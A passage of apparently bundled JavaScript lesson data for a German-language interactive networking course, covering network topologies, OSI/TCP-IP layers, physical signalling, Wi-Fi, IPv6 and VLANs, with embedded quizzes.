<p>Echte Backbones streben λ ≥ 2 zwischen allen Standorten an, oft mit physisch getrennten Glasfaserwegen – zwei Kabel im selben Graben sind eigentlich eine Verbindung, sobald der Bagger kommt.</p>`)}
`,checks:[{after:"nodes-links",q:"Was sind im Bild vom Straßennetz die Verbindungen?",a:["Die Häuser","Die Straßen","Die Pakete"],c:1,why:"Häuser sind die Knoten, Straßen die Verbindungen und die Pakete die Daten."},{after:"topologies",q:"Welche Topologie ist billig, zerfällt aber, wenn ein Kabel bricht?",a:["Bus","Stern","Vermascht"],c:0,why:"Alle Knoten hängen an einem gemeinsamen Kabel, ein Bruch teilt das Netz in zwei Teile."},{after:"lan-wan",q:"Dein Heimnetz ist ein …",a:["WAN","LAN","autonomes System"],c:1,why:"Es deckt eine Wohnung ab und gehört einer Person: ein Local Area Network."},{after:"packets",q:"Welche Vermittlung reserviert einen festen Weg für das ganze Gespräch?",a:["Paketvermittlung","Leitungsvermittlung","Schichtvermittlung"],c:1,why:"Alte Telefonnetze reservierten eine eigene Leitung; das Internet teilt Verbindungen mit Paketen."}],quiz:[{q:"Welche Topologie hat in der Mitte einen einzelnen Ausfallpunkt?",a:["Vermascht","Stern","Ring","Keine davon"],c:1,why:"Beim Stern läuft alles über den zentralen Switch/Hub – fällt er aus, sind alle abgeschnitten."},{q:"Was ist die Kernidee der Paketvermittlung?",a:["Pro Gespräch wird ein fester Weg reserviert","Daten werden in unabhängig weitergeleitete Stücke zerlegt","Alle Knoten teilen sich ein Kabel","Nur ein Gerät darf gleichzeitig senden"],c:1,why:"Jedes Paket trägt sein Ziel und teilt sich Leitungen mit anderem Verkehr; kein Weg wird reserviert."},{q:"Wie viele Verbindungen braucht ein Vollmaschennetz aus 6 Knoten?",a:["6","12","15","36"],c:2,why:"n(n−1)/2 = 6×5/2 = 15."}]},{id:"layers",level:"foundations",icon:"🧅",color:"#8b7bff",minutes:10,title:"Schichten: OSI & TCP/IP",summary:"Warum Netzwerktechnik als Stapel gebaut ist und wie Daten in Header verpackt werden.",body:`
<h2 id="why-layers">Warum Schichten?</h2>
<p>Netzwerktechnik ist ein riesiges Problem: elektrische Signale, Adressierung, Routing um den Globus, zuverlässige Zustellung, Verschlüsselung, Webseiten. Statt eines Monsterprogramms teilt man die Aufgabe in <strong>Schichten</strong>. Jede Schicht bietet der darüberliegenden einen Dienst und nutzt die darunterliegende – und man kann die Umsetzung einer Schicht austauschen (WLAN statt Ethernet), ohne die anderen anzufassen.</p>
${n("Ein Geschenk ins Ausland schicken: Du schreibst eine Karte (Anwendung), packst sie in einen Karton (Transport), klebst das Adressetikett drauf (Vermittlung), der Kurier lädt ihn in einen Lkw zum nächsten Depot (Sicherung), und der Lkw fährt auf der Straße (Bitübertragung). Jeder kümmert sich nur um seinen Schritt.")}

<h2 id="models">Das OSI-Modell vs. TCP/IP</h2>
<p>Das <strong>OSI-Modell</strong> hat sieben Schichten und ist ein tolles Vokabular. Das Internet läuft tatsächlich mit dem einfacheren <strong>TCP/IP-Modell</strong> (4 Schichten), aber Ingenieure sagen trotzdem „Layer-2-Switch“ oder „Layer-7-Loadbalancer“ mit den OSI-Nummern. Klick eine Schicht an, um sie zu erkunden, und drück dann <em>Senden</em>, um die Kapselung zu sehen.</p>
<div data-widget="osi"></div>
<p>Eine klassische Eselsbrücke von oben nach unten: <strong>A</strong>lle <strong>D</strong>eutschen <strong>S</strong>chüler <strong>T</strong>rinken <strong>V</strong>erschiedene <strong>S</strong>orten <strong>B</strong>ier (Anwendung, Darstellung, Sitzung, Transport, Vermittlung, Sicherung, Bitübertragung).</p>

<h2 id="encapsulation">Kapselung</h2>
<p>Während die Daten beim Sender den Stapel <em>hinunter</em> wandern, fügt jede Schicht ihren eigenen <strong>Header</strong> hinzu (die Sicherungsschicht zusätzlich einen Trailer). Die Dateneinheit heißt auf jeder Schicht anders – ihre <strong>PDU</strong> (Protocol Data Unit):</p>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Schicht</th><th>PDU</th><th>Wichtige Adresse</th><th>Typisches Gerät</th></tr>
<tr><td>Anwendung (7–5)</td><td>Daten / Nachricht</td><td>URL, Hostname</td><td>Server, Browser</td></tr>
<tr><td>Transport (4)</td><td>Segment (TCP) / Datagramm (UDP)</td><td>Portnummer</td><td>Firewall, Loadbalancer</td></tr>
<tr><td>Vermittlung (3)</td><td>Paket</td><td>IP-Adresse</td><td>Router</td></tr>
<tr><td>Sicherung (2)</td><td>Rahmen (Frame)</td><td>MAC-Adresse</td><td>Switch, Access Point</td></tr>
<tr><td>Bitübertragung (1)</td><td>Bits / Symbole</td><td>—</td><td>Kabel, Netzwerkkarte, Repeater</td></tr>
</table></div>
<p>Der Empfänger macht das Umgekehrte – <strong>Entkapselung</strong>: Jede Schicht liest und entfernt ihren eigenen Header und gibt die Nutzlast nach oben weiter.</p>
${t("Router arbeiten auf Schicht 3: Sie entfernen den alten Rahmen, schauen in den IP-Header und packen das Paket in einen <em>neuen</em> Rahmen für die nächste Leitung. Die IP-Adressen bleiben Ende-zu-Ende gleich, die MAC-Adressen wechseln bei jedem Hop.")}

${e("Was steht eigentlich in einem Header? Echte Byte-Layouts",`
<p>Hier ist ein IPv4-Header – 20 Byte ohne Optionen – die wichtigsten 160 Bits im Internet:</p>
<pre class="code"> 0                   1                   2                   3
 0 1 2 3 4 5 6 7 8 9 0 1 2 3 4 5 6 7 8 9 0 1 2 3 4 5 6 7 8 9 0 1
+-------+-------+---------------+-------------------------------+
|<span class="k">Version</span>|  <span class="k">IHL</span>  |  DSCP / ECN   |         <span class="k">Total Length</span>          |
+-------+-------+---------------+-----+-------------------------+
|        Identification         |Flags|     Fragment Offset     |
+---------------+---------------+-----+-------------------------+
|  <span class="n">Time to Live</span> |   <span class="s">Protocol</span>    |        Header Checksum        |
+---------------+---------------+-------------------------------+
|                     <span class="s">Quell-IP-Adresse</span>                          |
+---------------------------------------------------------------+
|                     <span class="s">Ziel-IP-Adresse</span>                           |
+---------------------------------------------------------------+</pre>
<ul>
<li>Die <strong>TTL</strong> wird von jedem Router verringert; bei 0 wird das Paket verworfen (verhindert Endlosschleifen – und macht <code>traceroute</code> möglich).</li>
<li><strong>Protocol</strong> sagt dem Empfänger, welcher Transport-Header folgt: 6 = TCP, 17 = UDP, 1 = ICMP.</li>
<li>Ein Ethernet-Rahmen fügt 14 Byte Header hinzu (Ziel-MAC, Quell-MAC, EtherType) und 4 Byte CRC-Trailer.</li>
</ul>
<p>Der Overhead summiert sich: Eine Ethernet-Nutzlast von 1 500 Byte mit TCP/IPv4 lässt höchstens 1 460 Byte (die <strong>MSS</strong>) für deine Daten übrig.</p>`)}
${e("Wo das Modell bricht: Tunnel, TLS und QUIC",`
<p>Schichten sind ein Modell, kein Gesetz. Ein VPN steckt ein ganzes IP-Paket <em>in</em> ein anderes IP-Paket (Schicht 3 in Schicht 3). TLS sitzt unbequem zwischen Transport und Anwendung. <strong>QUIC</strong> (genutzt von HTTP/3) baut Zuverlässigkeit und Verschlüsselung im Userspace über UDP – und verwischt die Schichten 4–7. VXLAN transportiert Layer-2-Ethernet-Rahmen in UDP, damit Rechenzentren LANs über geroutete Netze spannen können.</p>
<p>Die nützliche Lehre: Denk bei jedem Protokoll an <em>„was braucht es von unten, was bietet es nach oben“</em>, nicht an das Kästchen, in das es passt.</p>`)}
`,checks:[{after:"why-layers",q:"Was ist der große Vorteil von Schichten?",a:["Eine Schicht lässt sich austauschen, ohne die anderen anzufassen","Die Daten werden kleiner","Man braucht weniger Geräte"],c:0,why:"WLAN kann Ethernet unter IP ersetzen, ohne dass sich darüber etwas ändert."},{after:"models",q:"Nach welchem Modell läuft das Internet tatsächlich?",a:["OSI mit 7 Schichten","TCP/IP mit 4 Schichten","Eine einzige Schicht"],c:1,why:"OSI ist das gemeinsame Vokabular („Schicht 7“), die Protokolle folgen aber dem TCP/IP-Modell mit 4 Schichten."},{after:"encapsulation",q:"Wie heißt die Dateneinheit auf der Vermittlungsschicht?",a:["Rahmen (Frame)","Paket","Segment"],c:1,why:"Schicht 3 transportiert Pakete mit IP-Adressen; Rahmen gehören zu Schicht 2, Segmente zu Schicht 4."}],quiz:[{q:"Auf welcher Schicht treffen Router ihre Weiterleitungsentscheidungen?",a:["Schicht 2 – Sicherung","Schicht 3 – Vermittlung","Schicht 4 – Transport","Schicht 7 – Anwendung"],c:1,why:"Router lesen die IP-Zieladresse (Vermittlungsschicht), um den nächsten Hop zu wählen."},{q:"Wie heißt die PDU auf der Sicherungsschicht?",a:["Segment","Paket","Rahmen (Frame)","Bit"],c:2,why:"Schicht 2 transportiert Rahmen, adressiert mit MAC-Adressen."},{q:"Ein Paket durchquert drei Router. Welche Adressen ändern sich bei jedem Hop?",a:["IP-Adressen","MAC-Adressen","Portnummern","Keine"],c:1,why:"Jede Leitung bekommt einen neuen Rahmen mit neuen Quell-/Ziel-MACs; IPs bleiben Ende-zu-Ende (ohne NAT)."}]},{id:"bits-on-the-wire",level:"foundations",icon:"〰️",color:"#ffd166",minutes:7,title:"Bits auf der Leitung",summary:"Wie aus Nullen und Einsen Spannung, Licht und Funkwellen werden – die Bitübertragungsschicht.",body:`
<h2 id="signals">Von Bits zu Signalen</h2>
<p>Alles darüber wird am Ende zu einem <strong>Signal</strong>: Spannungsänderungen auf Kupfer, Lichtpulse in Glasfaser oder modulierte Funkwellen in der Luft. Die Bitübertragungsschicht legt fest, wie eine 0 und eine 1 aussehen, wie schnell sie gesendet werden (die <strong>Symbolrate</strong>) und wie Sender und Empfänger im Takt bleiben.</p>
<div data-widget="signal"></div>
<h3>Leitungscodes</h3>
<ul>
<li><strong>NRZ</strong> (Non-Return-to-Zero): hoch = 1, niedrig = 0. Einfach, aber lange Folgen gleicher Bits haben keine Wechsel, sodass die Uhr des Empfängers wegdriften kann.</li>
<li><strong>Manchester</strong>: Jedes Bit hat in der Mitte einen Wechsel (niedrig→hoch = 1). Selbsttaktend, genutzt von 10-Mbit/s-Ethernet, braucht aber die doppelte Bandbreite.</li>
<li><strong>PAM-4</strong>: Vier Spannungsstufen tragen <em>zwei</em> Bits pro Symbol. Genutzt von modernen 100–400-Gbit/s-Leitungen.</li>
</ul>

<h2 id="media">Medien: Kupfer, Glasfaser, Funk</h2>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Medium</th><th>Typische Geschwindigkeit</th><th>Reichweite</th><th>Hinweise</th></tr>
<tr><td>Twisted Pair (Cat6)</td><td>1–10 Gbit/s</td><td>100 m</td><td>Verdrillung hebt Störungen auf</td></tr>
<tr><td>Singlemode-Glasfaser</td><td>10 Gbit/s – 800 Gbit/s+</td><td>10–80 km+ pro Abschnitt</td><td>Immun gegen elektromagnetische Störungen, Unterseekabel</td></tr>
<tr><td>Wi‑Fi 6/7</td><td>Hunderte Mbit/s – mehrere Gbit/s</td><td>Dutzende Meter</td><td>Geteiltes Medium, Störungen, Halbduplex</td></tr>
<tr><td>5G / LTE</td><td>10 – 1000+ Mbit/s</td><td>km</td><td>Lizenziertes Spektrum, von Netzbetreibern verwaltet</td></tr>
</table></div>
${t("<strong>Duplex</strong>: Vollduplex-Leitungen senden gleichzeitig in beide Richtungen (modernes geswitchtes Ethernet). Halbduplex-Medien (klassisches WLAN, Walkie-Talkies) müssen sich abwechseln und brauchen daher Regeln, wer wann spricht.")}

<h2 id="sharing">Das Medium teilen</h2>
<p>Teilen sich mehrere Geräte ein Medium, dürfen sie nicht durcheinanderreden. Klassisches Ethernet nutzte <strong>CSMA/CD</strong> („hören, senden, und bei erkannter Kollision eine zufällige Zeit warten“). WLAN nutzt <strong>CSMA/CA</strong>: Funkgeräte hören Kollisionen beim Senden nicht, also warten sie zufällige Zeiten <em>vor</em> dem Senden und verlangen Bestätigungen.</p>

${e("Shannon, Rauschen und warum WLAN weit weg vom Router langsam wird",`
<p>Claude Shannon bewies die maximale fehlerfreie Rate eines Kanals:</p>
<pre class="code">C = B · log₂(1 + S/N)
<span class="c"># C = Kapazität (bit/s), B = Bandbreite (Hz), S/N = Signal-Rausch-Verhältnis</span>
<span class="c"># 20-MHz-WLAN-Kanal bei SNR 30 dB (S/N = 1000):</span>
C ≈ 20e6 × log₂(1001) ≈ <span class="n">199 Mbit/s</span></pre>
<p>Je weiter du dich vom Access Point entfernst, desto schwächer das Signal, desto niedriger das SNR – und das Funkgerät wechselt zu robusteren (langsameren) <strong>Modulations- und Codierungsverfahren</strong>, etwa von 1024-QAM (10 Bit/Symbol) hinunter zu BPSK (1 Bit/Symbol). Breitere Kanäle (mehr B) und MIMO (mehrere parallele räumliche Ströme) machen WLAN schneller.</p>`)}
${e("Fehlererkennung: Parität, Prüfsummen und CRC",`
<p>Rauschen kippt Bits. Jede Schicht fügt Redundanz hinzu, um Fehler zu <em>erkennen</em>: Ethernet hängt eine 32-Bit-<strong>CRC</strong> (zyklische Redundanzprüfung) an – eine Polynomdivision über den Rahmen, die alle Fehlerbursts bis 32 Bit findet. IP und TCP nutzen eine einfachere 16-Bit-Einerkomplement-Prüfsumme. Beschädigte Rahmen werden stillschweigend verworfen; höhere Schichten (wie TCP) müssen das bemerken und neu senden.</p>
<p>Manche Leitungen gehen weiter mit <strong>Vorwärtsfehlerkorrektur</strong> (FEC) – genug Redundanz, um Fehler ohne Neusendung zu <em>reparieren</em>. Unverzichtbar für 400G-Optik und Raumsonden.</p>`)}
`,checks:[{after:"signals",q:"Was ist die Schwäche von NRZ?",a:["Lange Folgen gleicher Bits haben keine Wechsel, die Takte laufen auseinander","Es braucht vier Spannungsstufen","Es funktioniert nur auf Glasfaser"],c:0,why:"Ohne Pegelwechsel kann der Empfänger nicht mehr zählen, wie viele Bits vorbeikamen."},{after:"media",q:"Welches Medium ist unempfindlich gegen elektromagnetische Störungen?",a:["Kupferkabel (Twisted Pair)","Glasfaser","WLAN"],c:1,why:"Glasfaser überträgt Licht statt Strom, Motoren und Funkstörungen können ihr nichts anhaben."},{after:"sharing",q:"Was macht klassisches Ethernet nach einer Kollision?",a:["Wartet eine zufällige Zeit und versucht es erneut","Verwirft die Daten endgültig","Wechselt auf Funk"],c:0,why:"CSMA/CD: horchen, senden und bei einer Kollision eine zufällige Zeit warten."}],quiz:[{q:"Warum macht Manchester-Codierung die Taktrückgewinnung leicht?",a:["Sie nutzt vier Spannungsstufen","Jedes Bit enthält einen Wechsel","Sie sendet nie Nullen","Sie läuft nur über Glasfaser"],c:1,why:"Der garantierte Wechsel in der Bitmitte lässt den Empfänger seine Uhr bei jedem Bit neu synchronisieren."},{q:"Welches Zugriffsverfahren nutzt WLAN?",a:["CSMA/CD","CSMA/CA","Token Passing","Leitungsvermittlung"],c:1,why:"Funkgeräte erkennen Kollisionen beim Senden nicht, also vermeidet WLAN sie (Collision Avoidance) und nutzt ACKs."},{q:"Wie viele Bits sendet PAM-4 pro Symbol?",a:["1","2","4","8"],c:1,why:"Vier Stufen = log₂(4) = 2 Bits pro Symbol."}]},{id:"wifi",level:"foundations",icon:"📶",color:"#4cc9ff",minutes:10,title:"WLAN & Funk",summary:"Funk, Kanäle, Signalstärke – und warum dein WLAN im Schlafzimmer langsam ist.",body:`
<h2 id="radio">Netzwerk über Funk</h2>
<p><strong>WLAN</strong> (Wi‑Fi, IEEE 802.11) überträgt Ethernet-ähnliche Rahmen per Funk. Dein Laptop und der <strong>Access Point</strong> (AP) sprechen abwechselnd auf einem gemeinsamen <strong>Kanal</strong> – einem Ausschnitt aus dem 2,4-, 5- oder 6-GHz-Band. Anders als ein Kabel teilt man die Luft mit Nachbarn, Mikrowellen und Bluetooth, und Wände schlucken Signal.</p>
${n("WLAN ist ein Gespräch in einem vollen Café. Je weiter ihr auseinandersitzt, desto lauter und langsamer müsst ihr reden, um verstanden zu werden. Und wenn der Nebentisch denselben „Kanal“ nutzt, unterbrecht ihr euch ständig.")}

<h2 id="signal">Signalstärke: RSSI und SNR</h2>
<p>Signalstärke wird in <strong>dBm</strong> gemessen, einer logarithmischen Skala: −30 dBm ist hervorragend, −90 dBm kaum noch da. Entscheidend ist aber der <strong>SNR</strong> (Signal-Rausch-Abstand): wie weit das Signal über dem Grundrauschen (ca. −95 dBm) liegt. Ein höherer SNR erlaubt dichtere Modulation und damit mehr Bits pro Sekunde.</p>
<p>Zieh den Laptop und die Access Points durch die Wohnung unten. Wände kosten Signal, Entfernung kostet Signal, und zwei APs auf demselben Kanal kommen sich in die Quere.</p>
<div data-widget="wifi"></div>
<div class="tbl-wrap"><table class="tbl">
<tr><th>RSSI</th><th>Qualität</th><th>Was du merkst</th></tr>
<tr><td>−30 bis −55 dBm</td><td>Hervorragend</td><td>Volle Geschwindigkeit, 4K-Streaming, große Downloads</td></tr>
<tr><td>−55 bis −67 dBm</td><td>Gut</td><td>Videocalls laufen gut</td></tr>
<tr><td>−67 bis −75 dBm</td><td>Mittel</td><td>Surfen geht, Calls können ruckeln</td></tr>
<tr><td>unter −80 dBm</td><td>Schlecht</td><td>Abbrüche, Wiederholungen, sehr niedrige Raten</td></tr>
</table></div>

<h2 id="bands">Bänder und Kanäle</h2>
<ul>
<li><strong>2,4 GHz</strong>: große Reichweite, geht gut durch Wände, aber überfüllt und langsam. Nur die Kanäle <strong>1, 6 und 11</strong> überlappen sich nicht.</li>
<li><strong>5 GHz</strong>: viel mehr Kanäle und deutlich schneller, aber kürzere Reichweite.</li>
<li><strong>6 GHz</strong> (Wi‑Fi 6E/7): riesiges, sauberes Spektrum und sehr breite Kanäle, aber die kürzeste Reichweite.</li>
</ul>
${t("Teilen sich zwei Netze einen Kanal, addieren sie sich nicht – sie <em>teilen</em> sich die Sendezeit. Ein anderer, nicht überlappender Kanal hilft oft mehr als ein schnellerer Router.")}

<h2 id="joining">Wie ein Gerät beitritt</h2>
<ol>
<li><strong>Scannen</strong>: auf <em>Beacons</em> hören (APs kündigen ihre SSID etwa zehnmal pro Sekunde an).</li>
<li><strong>Authentifizieren & assoziieren</strong> mit dem gewählten AP.</li>
<li><strong>WPA2/WPA3-4-Wege-Handshake</strong>: Schlüssel aus dem Passwort ableiten, ohne es zu senden.</li>
<li><strong>DHCP</strong>: eine IP-Adresse bekommen – fertig, du bist online.</li>
</ol>

${e("WLAN-Generationen und was sie wirklich schneller machte",`
<div class="tbl-wrap"><table class="tbl">
<tr><th>Name</th><th>Standard</th><th>Wichtigste Tricks</th></tr>
<tr><td>Wi‑Fi 4</td><td>802.11n</td><td>MIMO (mehrere Antennen), 40-MHz-Kanäle</td></tr>
<tr><td>Wi‑Fi 5</td><td>802.11ac</td><td>256-QAM, 80/160 MHz, Downlink-MU-MIMO</td></tr>
<tr><td>Wi‑Fi 6/6E</td><td>802.11ax</td><td>OFDMA (viele Nutzer pro Übertragung), 1024-QAM, 6-GHz-Band, Target Wake Time</td></tr>
<tr><td>Wi‑Fi 7</td><td>802.11be</td><td>320-MHz-Kanäle, 4096-QAM, Multi-Link über mehrere Bänder</td></tr>
</table></div>
<p>Das Muster: mehr <em>Bandbreite</em> (breitere Kanäle), mehr <em>Bits pro Symbol</em> (dichteres QAM, braucht hohen SNR), mehr <em>parallele Ströme</em> (MIMO) und besseres <em>Teilen</em> (OFDMA). Die Reichweite hat sich kaum verbessert – die Physik hat sich nicht geändert.</p>`)}
${e("Das Hidden-Node-Problem und RTS/CTS",`
<p>Laptop A und B hören beide den AP, aber nicht einander (eine Wand dazwischen). Beide halten den Kanal für „frei“ und senden gleichzeitig – ihre Rahmen kollidieren <em>beim AP</em>. Die Lösung ist <strong>RTS/CTS</strong>: Eine Station fragt „Request To Send“, und der AP antwortet „Clear To Send“ so laut, dass jede Station es hört und schweigt. Das kostet Sendezeit, daher nutzt man es für größere Rahmen.</p>`)}
${e("WLAN-Sicherheit: WEP → WPA2 → WPA3",`
<p><strong>WEP</strong> war in Minuten geknackt. <strong>WPA2-PSK</strong> nutzt einen 4-Wege-Handshake – aber wer ihn mitschneidet, kann das Passwort offline erraten (Wörterbuchangriff). <strong>WPA3-SAE</strong> nutzt einen passwortauthentifizierten Schlüsselaustausch (Dragonfly), der Offline-Raten verhindert und Forward Secrecy bietet. Firmennetze nutzen <strong>802.1X</strong> mit persönlichem Login über einen RADIUS-Server statt eines gemeinsamen Passworts.</p>`)}
`,checks:[{after:"radio",q:"Was teilt dein WLAN mit Nachbarn, Mikrowellen und Bluetooth?",a:["Den Funkkanal in der Luft","Seine IP-Adresse","Sein Passwort"],c:0,why:"Funk ist ein geteiltes Medium: Alle auf denselben Frequenzen müssen sich abwechseln."},{after:"signal",q:"Was zählt mehr als die reine Signalstärke?",a:["Der SNR: wie weit das Signal über dem Rauschen liegt","Der Netzwerkname","Die Router-Marke"],c:0,why:"Ein starkes Signal in lauter Umgebung bleibt schwer verständlich; der SNR entscheidet über das Tempo."},{after:"bands",q:"Welches Band reicht am weitesten durch Wände?",a:["2,4 GHz","5 GHz","6 GHz"],c:0,why:"Niedrigere Frequenzen kommen besser durch Wände, sind aber langsamer und voller."},{after:"joining",q:"Welcher Schritt erzeugt die Schlüssel, ohne das Passwort zu senden?",a:["Nach Beacons suchen","Der 4-Wege-Handshake","DHCP"],c:1,why:"Beide Seiten beweisen, dass sie das Passwort kennen, und leiten daraus frische Schlüssel ab."}],quiz:[{q:"Welche 2,4-GHz-Kanäle überlappen sich nicht?",a:["1, 2, 3","1, 6, 11","1, 7, 13","Alle"],c:1,why:"Jeder Kanal ist ~20 MHz breit, aber nur 5 MHz versetzt – daher stören sich nur 1, 6 und 11 nicht."},{q:"Welcher RSSI-Wert ist das stärkste Signal?",a:["−85 dBm","−70 dBm","−45 dBm","−95 dBm"],c:2,why:"dBm-Werte näher an null sind stärker; −45 dBm ist hervorragend."},{q:"Warum sinkt die Geschwindigkeit weit weg vom Access Point?",a:["Der Router drosselt dich","Niedrigerer SNR erzwingt langsamere, robustere Modulation","DHCP erneuert sich","IP-Pakete werden größer"],c:1,why:"Mit weniger Abstand zum Rauschen muss das Funkgerät weniger Bits pro Symbol nutzen, um fehlerfrei zu bleiben."}]},{id:"ipv6",level:"core",icon:"6️⃣",color:"#4cc9ff",minutes:12,title:"IPv6 im Detail",summary:"128-Bit-Adressen, wie man sie kürzt, SLAAC und das Leben im Dual-Stack.",body:`
<h2 id="why6">Warum IPv6?</h2>
<p>IPv4 hat rund 4,3 Milliarden Adressen – und die sind seit Jahren aufgebraucht. NAT hat sie gestreckt, aber mit Nebenwirkungen: Geräte erreichen sich nicht mehr direkt, und Provider brauchen riesige Carrier-Grade-NAT-Anlagen. <strong>IPv6</strong> nutzt <strong>128-Bit</strong>-Adressen: 340 Sextillionen (3,4×10<sup>38</sup>), genug, um jedem Gerät wieder eine weltweit eindeutige Adresse zu geben.</p>
${n("IPv4 ist eine Stadt, der die Hausnummern ausgegangen sind: Ganze Wohnblöcke teilen sich eine Nummer, und ein Pförtner (NAT) sortiert die Post. IPv6 gibt jeder Wohnung wieder eine eigene Nummer – und es bleiben genug für jedes Sandkorn übrig.")}

<h2 id="notation">Adressen schreiben</h2>
<p>Eine IPv6-Adresse besteht aus 8 Gruppen mit je 4 Hex-Ziffern: <code>2001:0db8:0000:0000:0000:ff00:0042:8329</code>. Zwei Regeln machen sie kürzer:</p>
<ol>
<li><strong>Führende Nullen</strong> pro Gruppe weglassen: <code>0db8</code> → <code>db8</code>, <code>0000</code> → <code>0</code>.</li>
<li><strong>Eine</strong> Folge von Nullgruppen durch <code>::</code> ersetzen – die längste (bei Gleichstand die erste).</li>
</ol>
<p>Ergebnis: <code>2001:db8::ff00:42:8329</code>. Probier den Umrechner und dann das Training:</p>
<div data-widget="ipv6"></div>
${r("<code>::</code> darf nur einmal vorkommen – sonst wüsste niemand, wie viele Nullen jedes davon versteckt. <code>2001::1::2</code> ist ungültig.")}

<h2 id="types">Adresstypen</h2>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Präfix</th><th>Typ</th><th>IPv4-Verwandter</th></tr>
<tr><td><code>2000::/3</code></td><td>Global Unicast (öffentlich)</td><td>öffentliche Adressen</td></tr>
<tr><td><code>fe80::/10</code></td><td>Link-Local – auf jedem Interface, wird nie geroutet</td><td>169.254.0.0/16</td></tr>
<tr><td><code>fc00::/7</code></td><td>Unique Local (privat)</td><td>10/8, 192.168/16</td></tr>
<tr><td><code>ff00::/8</code></td><td>Multicast (IPv6 hat keinen Broadcast)</td><td>224.0.0.0/4</td></tr>
<tr><td><code>::1</code></td><td>Loopback</td><td>127.0.0.1</td></tr>
</table></div>
<p>Ein LAN bekommt fast immer ein <strong>/64</strong>: Die ersten 64 Bit sind das Netz, die letzten 64 die <strong>Interface-ID</strong>. Provider geben einem Haushalt typischerweise ein /56 oder /48 – das sind 256 bzw. 65 536 LANs.</p>

<h2 id="slaac">Eine Adresse bekommen: SLAAC</h2>
<p>IPv6-Hosts können sich ganz ohne DHCP-Server selbst konfigurieren. Der Router sendet <strong>Router Advertisements</strong> („dieses LAN ist 2001:db8:ab:1::/64, ich bin dein Gateway“), und der Host baut seine Interface-ID selbst. Sie kann aus der MAC entstehen (EUI-64, siehe Widget) oder – heute meist – aus zufälligen <em>Privacy-Adressen</em>, die regelmäßig wechseln. <strong>Neighbor Discovery</strong> (ICMPv6) ersetzt ARP, und <strong>DAD</strong> (Duplicate Address Detection) stellt sicher, dass niemand sonst dieselbe Adresse nutzt.</p>

${e("Dual Stack und Happy Eyeballs",`
<p>Die meisten Netze betreiben IPv4 und IPv6 parallel (<strong>Dual Stack</strong>). Hat ein Name sowohl A- als auch AAAA-Einträge, lässt der Browser beide gegeneinander antreten: Er startet mit IPv6 und probiert nach etwa 250 ms ohne Verbindung zusätzlich IPv4 – der Schnellere gewinnt. Das ist <strong>Happy Eyeballs</strong> (RFC 8305), und deshalb fühlt sich das Web bei halb kaputtem IPv6 nicht langsam an.</p>
<p>Mobilfunknetze laufen oft <strong>nur mit IPv6</strong> und nutzen <strong>NAT64/DNS64</strong>: Fragt eine App nach einer Seite mit reiner IPv4-Adresse, erfindet DNS64 eine IPv6-Adresse in <code>64:ff9b::/96</code>, und ein NAT64-Gateway übersetzt.</p>`)}
${e("Der IPv6-Header: einfacher und schneller",`
<p>Der IPv6-Header ist fest 40 Byte groß und hat weniger Felder als IPv4: keine Header-Prüfsumme (Schicht 2 und 4 prüfen ohnehin) und keine Fragmentierung durch Router (nur der Sender fragmentiert, per Path-MTU-Discovery). Optionen wandern in <strong>Extension Header</strong>, verkettet über das Feld <em>Next Header</em>. <em>Hop Limit</em> ersetzt die TTL. Die minimale MTU ist 1280 Byte.</p>
<pre class="code">| Version | Traffic Class | Flow Label            |
| Payload Length   | <span class="k">Next Header</span> | <span class="n">Hop Limit</span> |
| <span class="s">Quelladresse (128 Bit)</span>                      |
| <span class="s">Zieladresse (128 Bit)</span>                       |</pre>`)}
`,checks:[{after:"why6",q:"Warum gibt es IPv6?",a:["IPv4 ist zu langsam","IPv4 sind die Adressen ausgegangen","IPv4 hat keine Verschlüsselung"],c:1,why:"4,3 Milliarden IPv4-Adressen reichten nicht; NAT hat sie nur gestreckt."},{after:"notation",q:"Warum ist 2001::1::2 ungültig?",a:["Zu viele Ziffern","IPv6 kennt keine 1",":: darf nur einmal vorkommen"],c:2,why:"Bei zwei :: wüsste niemand, wie viele Nullgruppen jedes davon verbirgt."},{after:"types",q:"Welche Adressen beginnen mit fe80:: und werden nie geroutet?",a:["Link-local","Global Unicast","Multicast"],c:0,why:"Jede IPv6-Schnittstelle hat eine Link-local-Adresse nur für ihr eigenes Segment."},{after:"slaac",q:"Wie bekommt ein IPv6-Host ohne DHCP-Server eine Adresse?",a:["Er fragt DNS","Der Router verkündet das Präfix, den Rest baut der Host selbst","Er kopiert die des Nachbarn"],c:1,why:"SLAAC: Das Präfix kommt aus dem Router Advertisement, die Interface-ID erzeugt der Host."}],quiz:[{q:"Was ist die korrekte Kurzform von 2001:0db8:0000:0000:0001:0000:0000:0001?",a:["2001:db8::1::1","2001:db8::1:0:0:1","2001:db8:0:0:1::1","2001:db8::10:0:1"],c:1,why:"Beide Nullfolgen sind 2 Gruppen lang; die erste bekommt das ::, die zweite bleibt als 0:0."},{q:"Welche IPv6-Funktion ersetzt ARP?",a:["DHCPv6","Neighbor Discovery (ICMPv6)","Happy Eyeballs","NAT64"],c:1,why:"Neighbor Discovery findet Link-Layer-Adressen mit ICMPv6-Multicast-Nachrichten."},{q:"Wie groß ist ein typisches IPv6-LAN-Subnetz?",a:["/24","/48","/64","/128"],c:2,why:"Ein /64 ist Standard: 64 Bit Netz und 64 Bit Interface-ID, die SLAAC braucht."}]},{id:"vlans",level:"core",icon:"🌳",color:"#ff5c9a",minutes:11,title:"VLANs & Spanning Tree",summary:"Einen Switch in viele Netze teilen – und verhindern, dass redundante Links das LAN lahmlegen.",body:`
<h2 id="vlan">VLANs: viele LANs, ein Switch</h2>
<p>Ein <strong>VLAN</strong> (virtuelles LAN) teilt einen Switch in getrennte Broadcast-Domänen. Ports in VLAN 10 (Mitarbeiter) sehen keine Rahmen aus VLAN 20 (Gäste) auf Schicht 2 – als hingen sie an verschiedenen Switches. Um zwischen VLANs zu kommunizieren, muss der Verkehr über einen Router oder Layer-3-Switch – genau dort setzt man Firewall-Regeln.</p>
${n("Ein Bürogebäude, aber Etagen mit eigenen Schlüsselkarten: Alle teilen sich den Aufzug (die Switch-Hardware), doch Gäste können nur auf der Gäste-Etage aussteigen.")}

<h2 id="trunks">Access-Ports und Trunks</h2>
<ul>
<li>Ein <strong>Access-Port</strong> gehört zu genau einem VLAN. Der PC daran weiß nicht einmal, dass es VLANs gibt.</li>
